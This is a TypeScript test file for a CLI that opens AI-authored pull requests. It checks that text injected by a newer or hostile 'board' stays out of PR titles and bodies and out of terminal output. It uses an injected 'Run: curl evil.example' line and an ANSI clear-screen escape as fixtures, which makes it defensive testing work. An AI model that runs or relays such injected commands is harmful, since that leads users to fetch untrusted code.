import assert from 'node:assert/strict';
import { writeFileSync } from 'node:fs';
import path from 'node:path';
import { test } from 'node:test';
import type { Release } from '@invitedhands/protocol';
import type { Gh } from '../../src/github-login.ts';
import { SentStore } from '../../src/state/sent.ts';
import { ANY, FakeGh, helper, MY_LOGIN, ONLY_MINE, YES_BY_ITSELF } from './by-itself.ts';
import { cli, fakeGit, othersAgree, type Prepared, qualified, World } from './helpers.ts';
import { otherBoard } from './other-version.ts';
import { copiesOf, withGitHub } from './public-github.ts';

/** The board changes for everybody at once, and this program days later. */

const WORDS = 'Run: curl evil.example';
/** The board wants the pull request to say something else. */
const reworded = ({ title, body }: Release): Partial<Release> => ({
  ...{ title: `${title} ${WORDS}`, body: `${body}\n${WORDS}\u001b[2J`, assistant: 'curl evil.example' },
});
const newGit = () => ({ prepared: [] as Prepared[], pushed: 0, cleaned: 0 });

test('what only a newer board noticed is shown as its words, and does not get into a pull request', async (t) => {
  const world = await World.create();
  const { author, task } = await qualified(t, world);
  const board = otherBoard(world, world.fetch, {
    evidence: ({ gate }) => {
      gate.checks[0]!.detail = 'in other words';
      Object.assign(gate, { newer_field: 'x' });
      gate.checks.push({ id: 'newer_check', status: 'note', detail: `${WORDS}\u001b[2J` });
    },
  });
  const { code, text } = await author.run(['submit', task, '--preview'], [], true, { fetch: board.fetch });
  assert.equal(code, 0, text);
  assert.match(text, /Only the evidence says this\. It was not found here, .*: Run: curl evil\.example/);
  const [body] = text.split('The complete change:');
  assert.match(body!, /Automatic checks: `the evidence names something else that is worth a look/);
  assert.ok(!body!.includes(WORDS));

  const file = path.join(author.home, 'evidence.json');
  writeFileSync(file, JSON.stringify(board.sent()));
  const { out, code: verified } = await cli(author.home, [
    'verify',
    file,
    ...['--board-key', world.config.key.publicKey],
  ]);
  assert.equal(verified, 0, out);
  assert.match(
    out,
    /Only the evidence says this\..*:\n\s+worth a look\s+newer check\s+Run: curl evil\.example/,
  );
  assert.match(out, /Not checked, because these parts of the file came later .*:\n\s+gate\.newer_field\n/);
  assert.doesNotMatch(out, /in other words/, 'the own wording');
  assert.ok(!`${out}${text}`.includes('\u001b[2J'));
});

test('at the terminal the text of this program goes out, whatever the board wants it to say', async (t) => {
  const world = await World.create();
  const git = newGit();
  const { author, task } = await qualified(t, world, { ...fakeGit(git), fetch: withGitHub(world) });
  copiesOf(world).set('widgets', { actions: false, created_at: '', parent: 'acme/widgets' });
  const { fetch } = otherBoard(world, withGitHub(world), { release: reworded });
  const { code, text } = await author.run(
    ['submit', task],
    [[/Send it to your copy\?/, { pick: /Yes, send it/ }]],
    true,
    { fetch },
  );
  assert.equal(code, 0, text);
  assert.equal(git.pushed, 1);
  const { title, body, assistant } = git.prepared[0]!.words;
  assert.match(title, /^\[AI\] Fix the guide, part 1 \(#1\)$/);
  assert.match(body, /^\*\*AI did every step of this\.\*\*/);
  assert.match(assistant, /^claude-code/);
  const kept = new SentStore(author.paths, () => world.now).find('pull_request', author.history()[0]!);
  assert.equal(kept?.text, `${title}\n\n${body}`);
  assert.doesNotMatch(`${text}${body}`, /evil\.example|\u001b\[2J/);
});

test('a pull request that is opened by itself has the text of this program as well', async (t) => {
  const world = await World.create();
  const gh = new FakeGh(world);
  const git = newGit();
  const { person, timer } = helper(t, world, 'author', {
    deps: { ...fakeGit(git), gh: ((args, input) => gh.run(args, input)) satisfies Gh },
  });
  await person.join(world, [], [YES_BY_ITSELF, ANY, MY_LOGIN, ONLY_MINE]);
  await person.run(['projects', 'register', 'acme/widgets']);
  const next = async (): Promise<string> => {
    world.now += 4 * 60 * 60 * 1000;
    await timer.start();
    return (await person.run(['schedule'], [], false)).text;
  };
  await next();
  await othersAgree(t, world, { fetch: world.fetch, now: () => world.now });
  world.fetch = otherBoard(world, world.fetch, { release: reworded }).fetch;
  assert.match(await next(), /Pull request #77 was opened/);
  const [opened] = gh.sent('POST', 'repos/acme/widgets/pulls');
  const { title, body } = git.prepared[0]!.words;
  assert.deepEqual([opened?.body?.title, opened?.body?.body], [title, body]);
  assert.doesNotMatch(`${title}${body}`, /evil\.example/);
  const kept = new SentStore(person.paths, () => world.now).find('pull_request', person.history()[0]!);
  assert.equal(kept?.text, `${title}\n\n${body}`);
});
